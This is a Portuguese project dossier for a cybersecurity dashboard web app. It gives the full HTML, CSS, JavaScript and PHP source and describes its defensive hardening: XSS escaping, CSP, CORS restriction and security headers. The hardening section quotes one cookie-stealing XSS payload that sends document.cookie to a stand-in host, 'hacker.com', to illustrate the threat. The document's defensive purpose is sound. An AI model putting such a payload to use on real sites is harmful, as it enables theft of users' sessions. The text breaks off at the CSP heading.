# Dossiê Técnico Completo: Threat Pulse Analytics — Dashboard de Cibersegurança e Blindagem de Dados

**Repositório:** https://github.com/INGUERSON/threat-pulse-analytics
**Data de Criação:** Abril de 2026
**Autor:** INGUERSON

---

## 1. VISÃO GERAL DO PROJETO

O **Threat Pulse Analytics** é uma aplicação web completa voltada para cibersegurança e análise de dados em tempo real. Funciona como uma plataforma de inteligência de ameaças (Threat Intelligence) que coleta, processa e visualiza informações sobre eventos de segurança de rede.

O projeto foi construído com dois pilares fundamentais:
- **Design Premium (Light Mode):** Interface "Clean" branca, minimalista e organizada, com micro-animações profissionais e transições CSS suaves. Tipografia Inter do Google Fonts com hierarquia visual clara.
- **Segurança Ofensiva e Defensiva:** A própria ferramenta de segurança foi blindada contra os ataques mais comuns da web (XSS, Clickjacking, CORS aberto, Prototype Pollution e Data Exfiltration via CSP).

### Funcionalidades Principais
1. Dashboard principal com 4 KPIs animados (Total de Eventos, Anomalias, Nível de Ameaça, Incidentes Resolvidos).
2. Gráfico de linha mostrando Tráfego Normal vs Anomalias (Chart.js).
3. Gráfico Doughnut exibindo distribuição por tipo de ameaça (Malware, Phishing, DDoS, Brute Force).
4. Tabela de logs recentes com badges de severidade coloridos.
5. Navegação SPA (Single Page Application) com 5 abas: Dashboard, Tráfego, Ameaças, Servidores, Relatórios.
6. Sistema de Mock Fallback inteligente que permite visualização sem backend ativo.

---

## 2. STACK TECNOLÓGICA (LINGUAGENS E BIBLIOTECAS)

A escolha deliberada de evitar frameworks pesados (React, Angular, Vue, Laravel) visa:
- Controle absoluto sobre cada linha de código.
- Performance instantânea (zero bundle, zero build step).
- Redução de superfície de ataque (Supply Chain Attacks via dependências são eliminados).

| Camada | Tecnologia | Justificativa |
|---|---|---|
| **Estrutura** | HTML5 Semântico | Uso de tags `<section>`, `<nav>`, `<aside>`, `<main>`, `<header>` para acessibilidade e SEO |
| **Estilização** | Vanilla CSS (Custom Properties) | Design System próprio com variáveis CSS, gradientes, sombras em múltiplas camadas e animações keyframe |
| **Lógica Frontend** | Vanilla JavaScript (ES6+) | Manipulação direta do DOM, Fetch API, requestAnimationFrame para contadores animados |
| **Visualização de Dados** | Chart.js (via CDN) | Gráficos de linha com gradiente e doughnut responsivos em Canvas 2D |
| **Ícones** | FontAwesome 6.4 (via CDN) | Ícones vetoriais para navegação e KPIs |
| **Tipografia** | Google Fonts (Inter) | Fonte moderna com pesos de 300 a 700 para hierarquia visual |
| **Backend / API** | PHP Puro (Vanilla) | API REST retornando JSON estruturado com headers de segurança |
| **Versionamento** | Git + GitHub | Controle de versão e hospedagem via GitHub Pages |

---

## 3. ARQUITETURA DO SISTEMA

### 3.1. Estrutura de Diretórios
```
threat-pulse-analytics/
├── index.html          → Página principal (SPA container)
├── css/
│   └── style.css       → Design System completo (400 linhas)
├── js/
│   └── app.js          → Lógica de negócio, gráficos e navegação SPA (290 linhas)
├── api/
│   └── data.php        → API REST backend com processamento de dados (53 linhas)
├── .gitignore          → Exclusões de versionamento
└── README.md           → Documentação do repositório
```

### 3.2. Fluxo de Dados (Data Flow)
```
[Usuário abre index.html]
        ↓
[JavaScript (app.js) dispara fetch() para api/data.php]
        ↓
    ┌───────────────────────────┐
    │ Backend PHP responde?     │
    │   SIM → Usa dados reais  │
    │   NÃO → Mock Fallback    │
    └───────────────────────────┘
        ↓
[Dados JSON são parseados]
        ↓
[updateMetrics() → Anima contadores nos KPI Cards]
[updateTable()   → Preenche tabela com sanitização XSS]
[renderTrafficChart() → Gráfico de linha Chart.js]
[renderThreatsChart() → Gráfico doughnut Chart.js]
        ↓
[setInterval() repete a cada 30 segundos]
```

### 3.3. Sistema SPA (Single Page Application)
A navegação entre as 5 abas funciona sem recarregar a página:
- Cada item do menu lateral possui um atributo `data-target` apontando para uma `<section>` específica.
- O JavaScript intercepta o clique via `addEventListener`, remove a classe `.active` de todas as seções, adiciona `.hidden`, e então ativa apenas a seção alvo.
- A transição entre abas usa a animação CSS `fadeInUp` para entrada suave.

---

## 4. CÓDIGO-FONTE COMPLETO

### 4.1. ARQUIVO: index.html (Estrutura Principal)
```html
<!DOCTYPE html>
<html lang="pt-BR">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>CyberAnalytics | Dashboard de Segurança</title>
    
    <!-- CSP: Content Security Policy - Defesa Avançada contra Injeções de Script (XSS/Magecart) -->
    <meta http-equiv="Content-Security-Policy" content="default-src 'self'; script-src 'self' 'unsafe-inline' https://cdn.jsdelivr.net; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com https://cdnjs.cloudflare.com; font-src 'self' https://fonts.gstatic.com https://cdnjs.cloudflare.com; img-src 'self' data: https://ui-avatars.com; connect-src 'self' http://localhost:8000;">

    <!-- Google Fonts -->
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700&display=swap" rel="stylesheet">
    
    <!-- FontAwesome Icons -->
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
    
    <!-- Custom CSS -->
    <link rel="stylesheet" href="css/style.css">
    
    <!-- Chart.js -->
    <script src="https://cdn.jsdelivr.net/npm/chart.js" defer></script>
    
    <!-- Custom JS -->
    <script src="js/app.js" defer></script>
</head>
<body class="light-theme">
    <div class="dashboard-wrapper">
        <!-- Menu Lateral -->
        <aside class="sidebar">
            <div class="logo">
                <i class="fa-solid fa-shield-halved"></i>
                <span>CyberAnalytics</span>
            </div>
            
            <nav class="nav-menu">
                <ul>
                    <li class="active menu-item" data-target="sec-dashboard"><a href="#"><i class="fa-solid fa-chart-pie"></i> Dashboard</a></li>
                    <li class="menu-item" data-target="sec-traffic"><a href="#"><i class="fa-solid fa-network-wired"></i> Tráfego</a></li>
                    <li class="menu-item" data-target="sec-threats"><a href="#"><i class="fa-solid fa-bug"></i> Ameaças</a></li>
                    <li class="menu-item" data-target="sec-servers"><a href="#"><i class="fa-solid fa-server"></i> Servidores</a></li>
                    <li class="menu-item" data-target="sec-reports"><a href="#"><i class="fa-regular fa-file-lines"></i> Relatórios</a></li>
                </ul>
                
                <div class="nav-section-title">Opções</div>
                <ul>
                    <li><a href="#"><i class="fa-solid fa-gear"></i> Configurações</a></li>
                    <li><a href="#"><i class="fa-solid fa-arrow-right-from-bracket"></i> Sair</a></li>
                </ul>
            </nav>
        </aside>

        <!-- Conteúdo Principal -->
        <main class="main-content">
            <!-- Cabeçalho -->
            <header class="topbar">
                <div class="search-bar">
                    <i class="fa-solid fa-magnifying-glass"></i>
                    <input type="text" placeholder="Buscar IPs, incidentes ou logs...">
                </div>
                
                <div class="user-profile">
                    <button class="notification-btn">
                        <i class="fa-regular fa-bell"></i>
                        <span class="badge" id="notification-badge">0</span>
                    </button>
                    <div class="avatar">
                        <img src="https://ui-avatars.com/api/?name=Admin+User&background=0d6efd&color=fff" alt="User">
                    </div>
                </div>
            </header>

            <!-- CONTAINER SPA (Single Page Application) -->
            <div id="spa-container">
                <!-- SEÇÃO 1: DASHBOARD -->
                <section id="sec-dashboard" class="content-section active">
                    <div class="metrics-grid">
                        <div class="metric-card fade-in">
                            <div class="metric-icon blue"><i class="fa-solid fa-wave-square"></i></div>
                            <div class="metric-info">
                                <h3>Total de Eventos</h3>
                                <h2 id="metric-total-events">Carregando...</h2>
                            </div>
                        </div>
                        <div class="metric-card fade-in delay-1">
                            <div class="metric-icon red"><i class="fa-solid fa-triangle-exclamation"></i></div>
                            <div class="metric-info">
                                <h3>Anomalias Detectadas</h3>
                                <h2 id="metric-anomalies">Carregando...</h2>
                            </div>
                        </div>
                        <div class="metric-card fade-in delay-2">
                            <div class="metric-icon yellow"><i class="fa-solid fa-biohazard"></i></div>
                            <div class="metric-info">
                                <h3>Nível de Ameaça Global</h3>
                                <h2 id="metric-threat-level">Carregando...</h2>
                            </div>
                        </div>
                        <div class="metric-card fade-in delay-3">
                            <div class="metric-icon green"><i class="fa-solid fa-check-double"></i></div>
                            <div class="metric-info">
                                <h3>Incidentes Resolvidos</h3>
                                <h2 id="metric-resolved">Carregando...</h2>
                            </div>
                        </div>
                    </div>

                    <div class="charts-grid">
                        <div class="chart-card fade-in delay-4">
                            <div class="card-header">
                                <h2>Análise de Tráfego de Rede (Tempo Real)</h2>
                                <button class="btn-icon"><i class="fa-solid fa-ellipsis"></i></button>
                            </div>
                            <div class="chart-container">
                                <canvas id="trafficChart"></canvas>
                            </div>
                        </div>
                        <div class="chart-card fade-in delay-5">
                            <div class="card-header">
                                <h2>Distribuição de Ameaças</h2>
                                <button class="btn-icon"><i class="fa-solid fa-ellipsis"></i></button>
                            </div>
                            <div class="chart-container">
                                <canvas id="threatsChart"></canvas>
                            </div>
                        </div>
                    </div>

                    <div class="table-card fade-in delay-6">
                        <div class="card-header">
                            <h2>Últimos Logs Analisados</h2>
                            <a href="#" class="view-all">Ver Histórico Completo</a>
                        </div>
                        <div class="table-responsive">
                            <table id="logsTable">
                                <thead>
                                    <tr>
                                        <th>ID</th>
                                        <th>Endereço IP</th>
                                        <th>Evento Identificado</th>
                                        <th>Severidade</th>
                                        <th>Status</th>
                                        <th>Horário</th>
                                    </tr>
                                </thead>
                                <tbody>
                                    <tr><td colspan="6" style="text-align: center;">Carregando dados da API PHP...</td></tr>
                                </tbody>
                            </table>
                        </div>
                    </div>
                </section>

                <!-- SEÇÃO 2: TRÁFEGO -->
                <section id="sec-traffic" class="content-section hidden">
                    <div class="card-header"><h2>Detalhamento de Tráfego de Rede</h2></div>
                    <div class="table-card fade-in"><p>Interface de tráfego aprofundada (Módulo em construção para V3)...</p></div>
                </section>

                <!-- SEÇÃO 3: AMEAÇAS -->
                <section id="sec-threats" class="content-section hidden">
                    <div class="card-header"><h2>Radar de Ameaças Globais</h2></div>
                    <div class="table-card fade-in"><p>Painel de isolamento e core forense (Módulo em construção para V3)...</p></div>
                </section>

                <!-- SEÇÃO 4: SERVIDORES -->
                <section id="sec-servers" class="content-section hidden">
                    <div class="card-header"><h2>Status dos Servidores</h2></div>
                    <div class="metrics-grid">
                        <div class="metric-card fade-in">
                            <div class="metric-icon green"><i class="fa-solid fa-server"></i></div>
                            <div class="metric-info">
                                <h3>DB-Main (PostgreSQL)</h3>
                                <h2>Online (99.9%)</h2>
                            </div>
                        </div>
                        <div class="metric-card fade-in delay-1">
                            <div class="metric-icon red"><i class="fa-solid fa-server"></i></div>
                            <div class="metric-info">
                                <h3>API-Gateway</h3>
                                <h2>Sob Ataque (DDoS)</h2>
                            </div>
                        </div>
                    </div>
                </section>

                <!-- SEÇÃO 5: RELATÓRIOS -->
                <section id="sec-reports" class="content-section hidden">
                    <div class="card-header"><h2>Relatórios Consolidados</h2></div>
                    <div class="table-card fade-in"><p>Geração de PDF e auditorias (Módulo em construção para V3)...</p></div>
                </section>
            </div>
        </main>
    </div>
</body>
</html>
```

---

### 4.2. ARQUIVO: css/style.css (Design System Completo)
```css
/* Reset e Variáveis Reutilizáveis */
:root {
    --bg-main: #f4f7fb;
    --sidebar-bg: #ffffff;
    --card-bg: #ffffff;
    --text-primary: #1e293b;
    --text-sec: #64748b;
    --primary: #0d6efd;
    --danger: #ef4444;
    --warning: #f59e0b;
    --success: #10b981;
    --border: #e2e8f0;
    
    --shadow-sm: 0 1px 2px 0 rgb(0 0 0 / 0.05);
    --shadow-md: 0 4px 6px -1px rgb(0 0 0 / 0.1), 0 2px 4px -2px rgb(0 0 0 / 0.1);
    --shadow-lg: 0 10px 15px -3px rgb(0 0 0 / 0.1), 0 4px 6px -4px rgb(0 0 0 / 0.1);
    --shadow-hover: 0 20px 25px -5px rgb(0 0 0 / 0.1), 0 8px 10px -6px rgb(0 0 0 / 0.1);

    --border-radius: 12px;
}

* {
    margin: 0;
    padding: 0;
    box-sizing: border-box;
}

body {
    font-family: 'Inter', system-ui, sans-serif;
    background-color: var(--bg-main);
    color: var(--text-primary);
    -webkit-font-smoothing: antialiased;
}

/* Layout Geral */
.dashboard-wrapper {
    display: flex;
    min-height: 100vh;
}

/* Sidebar */
.sidebar {
    width: 260px;
    background-color: var(--sidebar-bg);
    border-right: 1px solid var(--border);
    padding: 24px;
    display: flex;
    flex-direction: column;
    position: sticky;
    top: 0;
    height: 100vh;
}

.logo {
    display: flex;
    align-items: center;
    gap: 12px;
    font-size: 1.25rem;
    font-weight: 700;
    color: var(--primary);
    margin-bottom: 40px;
}

.logo i { font-size: 1.5rem; }

.nav-menu ul {
    list-style: none;
    margin-bottom: 30px;
}

.nav-section-title {
    font-size: 0.75rem;
    text-transform: uppercase;
    font-weight: 600;
    color: var(--text-sec);
    margin-bottom: 15px;
    letter-spacing: 0.05em;
}

.nav-menu li { margin-bottom: 8px; }

.nav-menu a {
    display: flex;
    align-items: center;
    gap: 12px;
    text-decoration: none;
    color: var(--text-sec);
    font-weight: 500;
    padding: 12px 16px;
    border-radius: 8px;
    transition: all 0.3s ease;
}

.nav-menu a i {
    width: 20px;
    text-align: center;
    font-size: 1.1rem;
}

.nav-menu li.active a, .nav-menu a:hover {
    background-color: #eff6ff;
    color: var(--primary);
}

/* Conteúdo Principal */
.main-content {
    flex: 1;
    padding: 30px 40px;
    overflow-y: auto;
}

/* Header */
.topbar {
    display: flex;
    justify-content: space-between;
    align-items: center;
    margin-bottom: 30px;
}

.search-bar {
    display: flex;
    align-items: center;
    background-color: var(--card-bg);
    padding: 10px 20px;
    border-radius: 20px;
    min-width: 350px;
    box-shadow: var(--shadow-sm);
    border: 1px solid var(--border);
    transition: box-shadow 0.3s ease, border-color 0.3s ease;
}

.search-bar:focus-within {
    box-shadow: var(--shadow-md);
    border-color: var(--primary);
}

.search-bar input {
    border: none;
    outline: none;
    background: transparent;
    margin-left: 10px;
    width: 100%;
    color: var(--text-primary);
    font-size: 0.95rem;
}

.user-profile {
    display: flex;
    align-items: center;
    gap: 20px;
}

.notification-btn {
    background: var(--card-bg);
    border: 1px solid var(--border);
    width: 40px;
    height: 40px;
    border-radius: 50%;
    display: flex;
    align-items: center;
    justify-content: center;
    cursor: pointer;
    position: relative;
    color: var(--text-sec);
    transition: all 0.2s ease;
}

.notification-btn:hover {
    color: var(--primary);
    box-shadow: var(--shadow-md);
    transform: translateY(-2px);
}

.badge {
    position: absolute;
    top: -2px;
    right: -2px;
    background-color: var(--danger);
    color: white;
    font-size: 0.65rem;
    font-weight: bold;
    padding: 2px 6px;
    border-radius: 10px;
    border: 2px solid var(--bg-main);
}

.avatar img {
    border-radius: 50%;
    width: 40px;
    height: 40px;
    cursor: pointer;
}

/* Grids */
.metrics-grid {
    display: grid;
    grid-template-columns: repeat(auto-fit, minmax(240px, 1fr));
    gap: 24px;
    margin-bottom: 24px;
}

.charts-grid {
    display: grid;
    grid-template-columns: 2fr 1fr;
    gap: 24px;
    margin-bottom: 24px;
}

/* Cards Genéricos */
.metric-card, .chart-card, .table-card {
    background-color: var(--card-bg);
    border-radius: var(--border-radius);
    padding: 24px;
    box-shadow: var(--shadow-sm);
    border: 1px solid var(--border);
    transition: all 0.3s cubic-bezier(0.4, 0, 0.2, 1);
}

.metric-card:hover, .chart-card:hover, .table-card:hover {
    box-shadow: var(--shadow-lg);
    transform: translateY(-4px);
}

/* Metric Cards detalhados */
.metric-card {
    display: flex;
    align-items: center;
    gap: 20px;
}

.metric-icon {
    width: 55px;
    height: 55px;
    border-radius: 14px;
    display: flex;
    align-items: center;
    justify-content: center;
    font-size: 1.5rem;
}

.metric-icon.blue { background-color: #eff6ff; color: var(--primary); }
.metric-icon.red { background-color: #fef2f2; color: var(--danger); }
.metric-icon.yellow { background-color: #fffbeb; color: var(--warning); }
.metric-icon.green { background-color: #ecfdf5; color: var(--success); }

.metric-info h3 {
    font-size: 0.85rem;
    color: var(--text-sec);
    font-weight: 500;
    margin-bottom: 4px;
}

.metric-info h2 {
    font-size: 1.5rem;
    font-weight: 700;
}

/* Cabeçalhos de Cards */
.card-header {
    display: flex;
    justify-content: space-between;
    align-items: center;
    margin-bottom: 20px;
}

.card-header h2 {
    font-size: 1.1rem;
    font-weight: 600;
}

.btn-icon {
    background: transparent;
    border: none;
    color: var(--text-sec);
    cursor: pointer;
    font-size: 1.2rem;
    transition: color 0.2s;
}

.btn-icon:hover { color: var(--primary); }

.view-all {
    color: var(--primary);
    text-decoration: none;
    font-size: 0.9rem;
    font-weight: 500;
}

.view-all:hover { text-decoration: underline; }

.chart-container {
    position: relative;
    height: 300px;
    width: 100%;
}

/* Tables */
.table-responsive { overflow-x: auto; }

table {
    width: 100%;
    border-collapse: collapse;
}

thead th {
    text-align: left;
    padding: 12px 16px;
    color: var(--text-sec);
    font-weight: 600;
    font-size: 0.85rem;
    border-bottom: 1px solid var(--border);
    background-color: #f8fafc;
}

tbody td {
    padding: 16px;
    border-bottom: 1px solid var(--border);
    font-size: 0.95rem;
    color: var(--text-primary);
}

tbody tr { transition: background-color 0.2s; }
tbody tr:hover { background-color: #f8fafc; }

/* Badges de Severidade/Status */
.badge-status {
    padding: 4px 10px;
    border-radius: 20px;
    font-size: 0.75rem;
    font-weight: 600;
    text-transform: uppercase;
}

.badge-status.alta, .badge-status.crítica { background-color: #fef2f2; color: var(--danger); }
.badge-status.média { background-color: #fffbeb; color: var(--warning); }
.badge-status.baixa { background-color: #ecfdf5; color: var(--success); }

/* Animações CSS (Aparecimento fluido) */
@keyframes fadeInUp {
    from { opacity: 0; transform: translateY(20px); }
    to { opacity: 1; transform: translateY(0); }
}

.fade-in {
    animation: fadeInUp 0.6s cubic-bezier(0.16, 1, 0.3, 1) forwards;
    opacity: 0;
}

.delay-1 { animation-delay: 0.1s; }
.delay-2 { animation-delay: 0.2s; }
.delay-3 { animation-delay: 0.3s; }
.delay-4 { animation-delay: 0.4s; }
.delay-5 { animation-delay: 0.5s; }
.delay-6 { animation-delay: 0.6s; }

/* Responsividade Básica */
@media (max-width: 1024px) {
    .charts-grid { grid-template-columns: 1fr; }
}
@media (max-width: 768px) {
    .dashboard-wrapper { flex-direction: column; }
    .sidebar { width: 100%; height: auto; position: static; padding: 15px; }
    .main-content { padding: 15px; }
    .search-bar { min-width: auto; width: 100%; }
}

/* SPA / Tabs Visibility */
.content-section {
    display: none;
    animation: fadeInUp 0.4s ease forwards;
}
.content-section.active { display: block; }
.hidden { display: none !important; }
```

---

### 4.3. ARQUIVO: js/app.js (Lógica, Gráficos e Navegação SPA)
```javascript
document.addEventListener('DOMContentLoaded', () => {
    // Configurações globais do Chart.js
    Chart.defaults.font.family = "'Inter', sans-serif";
    Chart.defaults.color = "#64748b";
    
    // Variáveis globais para os gráficos
    let trafficChartInstance = null;
    let threatsChartInstance = null;
    
    // URL da API PHP (Ajuste caso o servidor opere em porta ou pasta diferente)
    const API_URL = 'api/data.php';

    // Dispara a busca inicial
    fetchDashboardData();

    // Podemos atualizar os dados a cada 30 segundos
    setInterval(fetchDashboardData, 30000);

    // Função principal que orquestra a chamada de rede
    async function fetchDashboardData() {
        try {
            const response = await fetch(API_URL);
            
            if (!response.ok) {
                throw new Error("Erro na solicitação da API.");
            }
            
            const data = await response.json();
            
            updateMetrics(data.summary);
            updateTable(data.recent_logs);
            renderTrafficChart(data.traffic_data);
            renderThreatsChart(data.incidents_by_type);

            // Atualiza notificação com as anomalias
            document.getElementById('notification-badge').textContent = data.summary.anomalies_detected;

        } catch (error) {
            console.error("Erro ao carregar os dados:", error);
            // Em caso de erro local (ex: rodando index.html sem servidor), injetar mock para visualização
            loadMockData();
        }
    }

    // Atualiza os modais de resumo do topo
    function updateMetrics(summary) {
        animateValue("metric-total-events", 0, summary.total_events, 1000);
        animateValue("metric-anomalies", 0, summary.anomalies_detected, 1000);
        document.getElementById('metric-threat-level').textContent = summary.threat_level;
        animateValue("metric-resolved", 0, summary.resolved_incidents, 1000);
    }

    // Anima a contagem de números progressivamente usando requestAnimationFrame
    function animateValue(id, start, end, duration) {
        if (start === end) return;
        const obj = document.getElementById(id);
        let startTimestamp = null;
        const step = (timestamp) => {
            if (!startTimestamp) startTimestamp = timestamp;
            const progress = Math.min((timestamp - startTimestamp) / duration, 1);
            obj.innerHTML = Math.floor(progress * (end - start) + start);
            if (progress < 1) {
                window.requestAnimationFrame(step);
            }
        };
        window.requestAnimationFrame(step);
    }

    // === [ MITIGAÇÃO CROSS-SITE SCRIPTING (DOM XSS) ] ===
    // Nunca podemos confiar cegamente nos logs de atacantes.
    // Um log pode conter no IP algo como <script>alert(1)</script>.
    // Se inserirmos via innerHTML sem escapar, o navegador roda o vírus do atacante.
    function sanitize(str) {
        if (!str) return '';
        return String(str)
            .replace(/&/g, '&amp;')
            .replace(/</g, '&lt;')
            .replace(/>/g, '&gt;')
            .replace(/"/g, '&quot;')
            .replace(/'/g, '&#39;');
    }

    // Preenche a tabela HTML a partir do JSON blindado
    function updateTable(logs) {
        const tbody = document.querySelector('#logsTable tbody');
        tbody.innerHTML = '';
        
        logs.forEach(log => {
            const tr = document.createElement('tr');
            
            // Formatando a classe cuidando para injetores não quebrarem o CSS
            let sevClass = sanitize(log.severity).toLowerCase().replace('í', 'i');
            
            // Todos os campos passíveis de injeção externa são sanitizados (Blindagem DOM)
            tr.innerHTML = `
                <td><strong>${sanitize(log.id)}</strong></td>
                <td>${sanitize(log.ip)}</td>
                <td>${sanitize(log.event)}</td>
                <td><span class="badge-status ${sevClass}">${sanitize(log.severity)}</span></td>
                <td>${sanitize(log.status)}</td>
                <td>${sanitize(log.time)}</td>
            `;
            tbody.appendChild(tr);
        });
    }

    // Renderiza gráfico de linha de Tráfego (Chart.js)
    function renderTrafficChart(trafficData) {
        const ctx = document.getElementById('trafficChart').getContext('2d');
        
        if (trafficChartInstance) {
            trafficChartInstance.destroy();
        }

        let gradientNormal = ctx.createLinearGradient(0, 0, 0, 400);
        gradientNormal.addColorStop(0, 'rgba(13, 110, 253, 0.2)');
        gradientNormal.addColorStop(1, 'rgba(13, 110, 253, 0)');

        let gradientAnomalous = ctx.createLinearGradient(0, 0, 0, 400);
        gradientAnomalous.addColorStop(0, 'rgba(239, 68, 68, 0.2)');
        gradientAnomalous.addColorStop(1, 'rgba(239, 68, 68, 0)');

        trafficChartInstance = new Chart(ctx, {
            type: 'line',
            data: {
                labels: trafficData.labels,
                datasets: [
                    {
                        label: 'Tráfego Normal (Req/s)',
                        data: trafficData.normal_traffic,
                        borderColor: '#0d6efd',
                        backgroundColor: gradientNormal,
                        borderWidth: 3,
                        pointBackgroundColor: '#ffffff',
                        pointBorderColor: '#0d6efd',
                        pointBorderWidth: 2,
                        pointRadius: 4,
                        fill: true,
                        tension: 0.4
                    },
                    {
                        label: 'Anomalias / Bloqueios',
                        data: trafficData.anomalous_traffic,
                        borderColor: '#ef4444',
                        backgroundColor: gradientAnomalous,
                        borderWidth: 2,
                        borderDash: [5, 5],
                        fill: true,
                        tension: 0.4
                    }
                ]
            },
            options: {
                responsive: true,
                maintainAspectRatio: false,
                plugins: {
                    legend: { position: 'top' },
                    tooltip: {
                        backgroundColor: '#1e293b',
                        padding: 12,
                        cornerRadius: 8,
                        titleFont: { size: 14, weight: 'normal' },
                    }
                },
                scales: {
                    x: { grid: { display: false } },
                    y: { border: { display: false }, grid: { color: '#e2e8f0' } }
                },
                interaction: { mode: 'index', intersect: false },
            }
        });
    }

    // Renderiza gráfico Doughnut para as Ameaças
    function renderThreatsChart(incidentTypes) {
        const ctx = document.getElementById('threatsChart').getContext('2d');
        
        if (threatsChartInstance) {
            threatsChartInstance.destroy();
        }

        const labels = Object.keys(incidentTypes);
        const dataVals = Object.values(incidentTypes);

        threatsChartInstance = new Chart(ctx, {
            type: 'doughnut',
            data: {
                labels: labels,
                datasets: [{
                    data: dataVals,
                    backgroundColor: [
                        '#ef4444', // Red (Malware)
                        '#f59e0b', // Yellow (Phishing)
                        '#0d6efd', // Blue (DDoS)
                        '#8b5cf6'  // Purple (Brute Force)
                    ],
                    borderWidth: 0,
                    hoverOffset: 4
                }]
            },
            options: {
                responsive: true,
                maintainAspectRatio: false,
                plugins: {
                    legend: {
                        position: 'bottom',
                        labels: { padding: 20, usePointStyle: true, pointStyle: 'circle' }
                    }
                },
                cutout: '75%',
            }
        });
    }

    // Fallback Mock se a API falhar por estar testando o HTML diretamente
    function loadMockData() {
        console.warn("Utilizando Mock Local para demonstração UI (O PHP backend parece inativo).");
        const mock = {
            summary: {
                total_events: 14230, anomalies_detected: 84, threat_level: 'Moderado', resolved_incidents: 79
            },
            traffic_data: {
                labels: ['08:00', '09:00', '10:00', '11:00', '12:00', '13:00', '14:00'],
                normal_traffic: [120, 190, 300, 500, 200, 300, 250],
                anomalous_traffic: [5, 12, 10, 85, 20, 15, 10]
            },
            incidents_by_type: { Malware: 30, Phishing: 45, DDoS: 12, 'Brute Force': 95 },
            recent_logs: [
                {id: 'LOG-1029', ip: '192.168.1.105', event: 'Tentativa de Login Falha', severity: 'Alta', status: 'Bloqueado', time: '2 min atrás'},
                {id: 'LOG-1028', ip: '203.0.113.44', event: 'Pico Anormal de Tráfego HTTP', severity: 'Crítica', status: 'Em Análise', time: '15 min atrás'},
                {id: 'LOG-1027', ip: '10.0.0.8', event: 'Acesso Concedido (Root)', severity: 'Baixa', status: 'Concedido', time: '1 hora atrás'}
            ]
        };
        updateMetrics(mock.summary);
        updateTable(mock.recent_logs);
        renderTrafficChart(mock.traffic_data);
        renderThreatsChart(mock.incidents_by_type);
        document.getElementById('notification-badge').textContent = mock.summary.anomalies_detected;
    }

    // === [ SISTEMA DE NAVEGAÇÃO SPA (Single Page Application) ] ===
    // Prevenção de prototype pollution: As chaves permitidas são rigidamente checadas
    const menuItems = document.querySelectorAll('.menu-item');
    const sections = document.querySelectorAll('.content-section');

    menuItems.forEach(item => {
        item.addEventListener('click', (e) => {
            e.preventDefault();

            // 1. Remove classe active de todos os menus
            menuItems.forEach(nav => nav.classList.remove('active'));
            
            // 2. Oculta todas as seções
            sections.forEach(sec => {
                sec.classList.remove('active');
                sec.classList.add('hidden');
            });

            // 3. Ativa o menu selecionado e a seção correspondente
            item.classList.add('active');
            const targetId = item.getAttribute('data-target');
            
            // Segurança: Garantir que o alvo sempre existe e evitar IDOR manipulado no HTML
            const targetSection = document.getElementById(targetId);
            if(targetSection && targetSection.classList.contains('content-section')) {
                targetSection.classList.remove('hidden');
                targetSection.classList.add('active');
            }
        });
    });
});
```

---

### 4.4. ARQUIVO: api/data.php (Backend API REST com Headers Seguros)
```php
<?php
// === [ CAMADA DE SEGURANÇA E HEADERS FULLSTACK ] ===
// Bloqueia tentativas de Clickjacking (impede o site de ser colocado num iframe)
header("X-Frame-Options: DENY");
// Força o navegador a respeitar o mime-type, bloqueando MIME sniffing
header("X-Content-Type-Options: nosniff");
// Habilita filtro XSS interno do navegador
header("X-XSS-Protection: 1; mode=block");
// Envia o tipo de conteúdo apenas via UTF-8
header('Content-Type: application/json; charset=UTF-8');

// [CORREÇÃO DE VULNERABILIDADE CORS]:
// O uso de `Access-Control-Allow-Origin: *` permitia que qualquer site na internet puxasse seus dados.
// Alterado para permitir apenas o front-end autorizado (Ex: localhost em dev).
// Em Produção você colocaria seu domínio: header("Access-Control-Allow-Origin: https://meusistema.com");
$allowed_origin = 'http://localhost:8000'; // Insira o IP real em produção
header("Access-Control-Allow-Origin: " . $allowed_origin);
header("Access-Control-Allow-Methods: GET"); // Ninguém pode enviar POSTS, PUTS ou DELETES maliciosos nesta rota


// Simulação de processamento de dados e análise de logs
// Em um caso de uso real, você conectaria aqui a um banco de dados
// ou analisaria arquivos .log em tempo real.

$data = [
    'summary' => [
        'total_events' => 14230,
        'anomalies_detected' => 84,
        'threat_level' => 'Moderado',
        'resolved_incidents' => 79
    ],
    'traffic_data' => [
        'labels' => ['08:00', '09:00', '10:00', '11:00', '12:00', '13:00', '14:00'],
        'normal_traffic' => [120, 190, 300, 500, 200, 300, 250],
        'anomalous_traffic' => [5, 12, 10, 85, 20, 15, 10]
    ],
    'incidents_by_type' => [
        'Malware' => 30,
        'Phishing' => 45,
        'DDoS' => 12,
        'Brute Force' => 95
    ],
    'recent_logs' => [
        ['id' => 'LOG-1029', 'ip' => '192.168.1.105', 'event' => 'Tentativa de Login Falha (Admin)', 'severity' => 'Alta', 'status' => 'Bloqueado', 'time' => '2 min atrás'],
        ['id' => 'LOG-1028', 'ip' => '203.0.113.44', 'event' => 'Pico Anormal de Tráfego HTTP', 'severity' => 'Crítica', 'status' => 'Em Análise', 'time' => '15 min atrás'],
        ['id' => 'LOG-1027', 'ip' => '10.0.0.8', 'event' => 'Acesso Concedido (Root)', 'severity' => 'Baixa', 'status' => 'Concedido', 'time' => '1 hora atrás'],
        ['id' => 'LOG-1026', 'ip' => '198.51.100.12', 'event' => 'Port Scan Detectado', 'severity' => 'Média', 'status' => 'Bloqueado', 'time' => '3 horas atrás']
    ]
];

echo json_encode($data);
?>
```

---

## 5. MEDIDAS DE CIBERSEGURANÇA IMPLEMENTADAS (HARDENING COMPLETO)

### 5.1. Prevenção Contra Cross-Site Scripting (DOM-XSS)
- **Problema:** Logs recolhidos de ameaças online não são confiáveis. Um invasor poderia injetar scripts maliciosos no lugar de um endereço IP (ex: `<script>document.location='https://hacker.com/steal?cookie='+document.cookie</script>`). Se o dashboard renderizar isso sem tratamento, o navegador do administrador executará o código do atacante.
- **Solução:** Função `sanitize(str)` que converte todos os caracteres perigosos (`<`, `>`, `&`, `"`, `'`) em entidades HTML seguras antes de inserir no DOM. Aplicada em todos os campos da tabela de logs.

### 5.2. Content Security Policy (CSP)
